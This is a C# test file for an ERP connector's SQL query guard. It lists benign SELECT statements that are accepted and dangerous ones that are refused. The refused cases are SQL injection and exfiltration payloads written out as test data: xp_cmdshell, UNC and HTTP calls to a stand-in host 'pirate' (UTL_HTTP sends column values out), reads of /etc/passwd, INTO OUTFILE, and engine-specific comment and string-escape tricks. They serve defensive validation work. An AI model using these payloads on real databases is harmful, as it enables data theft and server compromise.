using ErpConnect.Connectors.Sdk;
using ErpConnect.Connectors.Sql;

namespace ErpConnect.Connectors.Tests;

/// <summary>
/// Red team des requêtes SELECT libres : chaque cas refusé est une attaque réelle (effet hors transaction, sortie de la
/// transaction, autre serveur, fichier, attente, SQL caché dans une chaîne) ou une ruse lexicale propre à un moteur.
/// Tests sans serveur ; les serveurs réels sont couverts par Reading_can_never_modify_the_database.
/// </summary>
public class SqlQueryGuardTests
{
    [Theory]
    [InlineData("SELECT code, montant FROM ecritures WHERE montant >= 100 ORDER BY code")]
    [InlineData("  with c as (select code, sum(montant) as total from ecritures group by code) select * from c order by code ;")]
    [InlineData("SELECT [lock], \"set\" FROM [dbo].[t] WHERE note = 'exec; delete' ORDER BY 1")]
    [InlineData("SELECT * FROM dbo.clients -- commentaire : delete, exec\n ORDER BY id")]
    [InlineData("SELECT * FROM t /* insert ici */ ORDER BY id")]
    [InlineData("SELECT a.b, c.d FROM base.dbo.t a JOIN base..u c ON c.id = a.id")]
    [InlineData("SELECT 'C:\\temp' AS chemin, updated_at, settings_id FROM t")]
    [InlineData("SELECT * FROM t WHERE nom LIKE '%O''Brien%'")]
    [InlineData("SELECT $$ texte $$ AS a, E'ligne\\n' AS b")]
    [InlineData("SELECT q'[l'été]' AS a FROM dual")]
    public void Legitimate_reads_are_accepted(string sql) => Should.NotThrow(() => SqlQueryGuard.Check(sql));

    [Theory]
    // Sortie de la transaction annulée (SQL Server enchaîne sans point-virgule) puis écriture validée.
    [InlineData("SELECT 1 COMMIT INSERT INTO t VALUES (1)")]
    [InlineData("SELECT 1 AS a BEGIN TRAN")]
    // Procédures et SQL dynamique.
    [InlineData("SELECT 1 EXEC xp_dirtree '\\\\pirate\\x'")]
    [InlineData("SELECT 1 EXEC('DROP TABLE t')")]
    [InlineData("SELECT 1 DECLARE @s NVARCHAR(100) SELECT @s")]
    // Autres serveurs : exfiltration ou authentification forcée.
    [InlineData("SELECT * FROM OPENROWSET('SQLNCLI', 'Server=pirate;Trusted_Connection=yes;', 'SELECT 1')")]
    [InlineData("SELECT * FROM OPENQUERY(lie, 'SELECT 1')")]
    [InlineData("SELECT * FROM serveurlie.base.dbo.clients")]
    [InlineData("SELECT * FROM sys.fn_get_audit_file('\\\\pirate\\x\\*', default, default)")]
    [InlineData("SELECT * FROM t WHERE chemin = '\\\\pirate\\partage'")]
    [InlineData("SELECT dblink('host=pirate', 'SELECT 1')")]
    [InlineData("SELECT UTL_HTTP.REQUEST('http://pirate/' || nom) FROM clients")]
    [InlineData("SELECT HTTPURITYPE('http://pirate/').GETCLOB() FROM dual")]
    // Fichiers du serveur.
    [InlineData("SELECT * FROM t INTO OUTFILE '/tmp/x.txt'")]
    [InlineData("SELECT load_file('/etc/passwd')")]
    [InlineData("SELECT pg_read_file('/etc/passwd')")]
    [InlineData("SELECT lo_export(1, '/tmp/x')")]
    // SQL caché dans une chaîne puis exécuté.
    [InlineData("SELECT * FROM query_to_xml('SELECT 1', true, true, '')")]
    [InlineData("SELECT DBMS_XMLGEN.GETXML('SELECT 1 FROM dual') FROM dual")]
    // Attentes volontaires, verrous.
    [InlineData("SELECT pg_sleep(30)")]
    [InlineData("SELECT SLEEP(30)")]
    [InlineData("SELECT 1 WAITFOR DELAY '0:0:30'")]
    [InlineData("SELECT * FROM t FOR UPDATE")]
    // Écriture déguisée.
    [InlineData("WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d")]
    [InlineData("SELECT * INTO copie FROM t")]
    [InlineData("SELECT 1; DROP TABLE t")]
    // Pas une lecture.
    [InlineData("EXEC sp_who")]
    [InlineData("")]
    public void Dangerous_reads_are_refused(string sql) => Should.Throw<ConnectorException>(() => SqlQueryGuard.Check(sql)).Kind.ShouldBe(ErrorKind.Permanent);

    [Theory]
    // MySQL : commentaire exécutable.
    [InlineData("SELECT 1 /*!50000 INTO OUTFILE '/tmp/x' */")]
    // MySQL : « --x » n'est pas un commentaire.
    [InlineData("SELECT 1--x\nINTO OUTFILE '/tmp/x'")]
    // MySQL : les commentaires ne s'imbriquent pas ; PostgreSQL et SQL Server, si.
    [InlineData("SELECT 1 /* /* */ , SLEEP(5) /* */ */")]
    // SQL Server : la barre oblique inverse n'échappe rien, la chaîne se ferme et EXEC est du code.
    [InlineData("SELECT 'a\\' EXEC xp_cmdshell 'dir' --'")]
    // PostgreSQL : chaîne $étiquette$ qui contient une apostrophe.
    [InlineData("SELECT $a$ ' $a$ , pg_sleep(5) -- '")]
    // Oracle : chaîne q'[ … ]' qui contient une apostrophe.
    [InlineData("SELECT q'[ ' ]' , DBMS_XMLGEN.GETXML('x') FROM dual -- '")]
    [InlineData("SELECT nq'[ ' ]' , UTL_HTTP.REQUEST('http://pirate') FROM dual -- '")]
    // Oracle : indication d'optimiseur.
    [InlineData("SELECT /*+ FULL(t) */ * FROM t")]
    // Fin de requête cachée à une lecture par une chaîne non terminée : la lecture du vrai moteur voit le code.
    [InlineData("SELECT 'a\\' , SLEEP(5) -- '")]
    public void Lexical_tricks_of_each_engine_are_refused(string sql) => Should.Throw<ConnectorException>(() => SqlQueryGuard.Check(sql));

    [Fact]
    public void A_connection_can_forbid_free_queries()
    {
        var deny = new ConnectorSettings(new Dictionary<string, string?> { ["queries"] = "deny" });
        Should.Throw<ConnectorException>(() => SqlConnector.CheckQuery("SELECT 1", deny)).Message.ShouldContain("tables nommées");
        SqlConnector.CheckQuery("SELECT 1 ;", new ConnectorSettings(new Dictionary<string, string?>())).ShouldBe("SELECT 1");
    }
}
